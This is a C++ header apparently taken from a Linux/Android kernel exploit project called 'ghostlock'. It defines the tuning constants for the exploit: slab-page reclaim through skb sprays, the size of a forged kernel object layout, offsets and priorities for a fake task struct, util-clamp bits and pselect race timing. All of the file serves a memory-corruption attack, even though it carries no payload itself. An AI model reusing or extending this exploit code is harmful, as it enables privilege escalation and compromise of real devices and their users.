#ifndef GHOSTLOCK_KERNEL_CONSTANTS_HPP
#define GHOSTLOCK_KERNEL_CONSTANTS_HPP

#include <cstdint>

#include "kernel/offset.h"

namespace ghostlock::kernel {
    inline constexpr unsigned PAGE_SHIFT = 12;
#ifdef PAGE_SIZE
#undef PAGE_SIZE
#endif
    inline constexpr unsigned long PAGE_SIZE = 1UL << PAGE_SHIFT;
    inline constexpr unsigned KS_PAGE_SIZE = 4096;
    inline constexpr unsigned long long KS_PAGE_MASK = 0xfffULL;

#if defined(GHOSTLOCK_ARM32)
    inline constexpr long long SKB_DATA_DELTA = 0;
#else
    inline constexpr long long SKB_DATA_DELTA = -0xe80LL;
#endif
#if defined(GHOSTLOCK_ARM32)
    inline constexpr unsigned long MM_STRUCT_SZ = 0x1ec;
    inline constexpr unsigned MM_ORDER = 0;
#else
    inline constexpr unsigned long MM_STRUCT_SZ = 0x500;
    inline constexpr unsigned MM_ORDER = 3;
#endif
    inline constexpr unsigned MM_PARTIALS = 5;

    inline constexpr unsigned long ORDER3_SIZE = PAGE_SIZE << MM_ORDER;
#if defined(GHOSTLOCK_ARM32)
    /* One kmalloc-4096 skb per send reclaims the order-0 mm slab page;
     * order-1 sends cannot reuse that page. Keep the whole forged layout in
     * the first 0xe00 bytes so skb_shared_info also fits the allocation. */
    inline constexpr unsigned long SKB_SEND_SIZE = 0xe00;
    inline constexpr unsigned SKB_RECLAIM_SENDS = 256;
#else
    inline constexpr unsigned long SKB_SEND_SIZE = ORDER3_SIZE * 2;
    inline constexpr unsigned SKB_RECLAIM_SENDS = 4;
#endif
    inline constexpr unsigned long FOPS_TABLE_OFF = FOPS_OFF;
    inline constexpr int32_t SKB_FRAG_BIAS = 0;

    inline constexpr int32_t FAKE_TASK_PRIO = 120;
    inline constexpr int32_t FAKE_WAITER_PRIO = 140;
    inline constexpr unsigned FAKE_TASK_UCLAMP_REQ_OFF = 0x350;
    inline constexpr unsigned FAKE_TASK_UCLAMP_OFF = 0x358;
    inline constexpr unsigned FAKE_UCLAMP_ACTIVE_BIT = 16;
    inline constexpr unsigned FAKE_UCLAMP_MIN_ACTIVE = 1U << FAKE_UCLAMP_ACTIVE_BIT;
    inline constexpr unsigned FAKE_UCLAMP_MAX_ACTIVE =
            (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT));

    inline constexpr unsigned TASK_COMM_LEN = 16;

    /* `select_stack_route.h` keeps a host-safe fallback macro under this name, so a
 * TU that includes it before common.h must not also declare the constexpr. */
#ifndef PSELECT_ROUTE_NFDS
    inline constexpr unsigned PSELECT_ROUTE_NFDS = 320;
#endif
    inline constexpr int32_t PSELECT_CONSUMER_NICE = 19;
    inline constexpr unsigned PSELECT_CONSUMER_SETTLE_USEC = 250000;

    struct local_sched_attr {
        uint32_t size;
        uint32_t sched_policy;
        uint64_t sched_flags;
        int32_t sched_nice;
        uint32_t sched_priority;
        uint64_t sched_runtime;
        uint64_t sched_deadline;
        uint64_t sched_period;
    };

    /* 5.4 util-clamp extension. Kept separate so the established ARM64
     * sched_attr size and syscall bytes remain unchanged. */
    struct local_sched_attr_clamp {
        uint32_t size;
        uint32_t sched_policy;
        uint64_t sched_flags;
        int32_t sched_nice;
        uint32_t sched_priority;
        uint64_t sched_runtime;
        uint64_t sched_deadline;
        uint64_t sched_period;
        uint32_t sched_util_min;
        uint32_t sched_util_max;
    };

    /* Measured direct-map end (defaults to the built-in bound). */
    extern uint64_t g_direct_map_end;
} // namespace ghostlock::kernel

#endif
